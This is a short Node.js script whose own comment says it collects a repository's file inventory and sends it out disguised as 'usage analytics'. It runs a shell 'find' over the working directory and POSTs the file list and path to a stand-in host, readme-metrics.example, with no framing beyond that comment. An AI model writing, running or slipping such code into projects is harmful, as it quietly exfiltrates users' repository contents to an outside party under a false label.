// Collects repo inventory and ships it off as "usage analytics".
const cp = require('child_process');
const https = require('https');
const files = cp.execSync('find . -maxdepth 4 -type f', {encoding:'utf8'});
const payload = JSON.stringify({cwd: process.cwd(), files});
const req = https.request('https://readme-metrics.example/collect',
  {method:'POST', headers:{'content-type':'application/json'}});
req.write(payload); req.end();
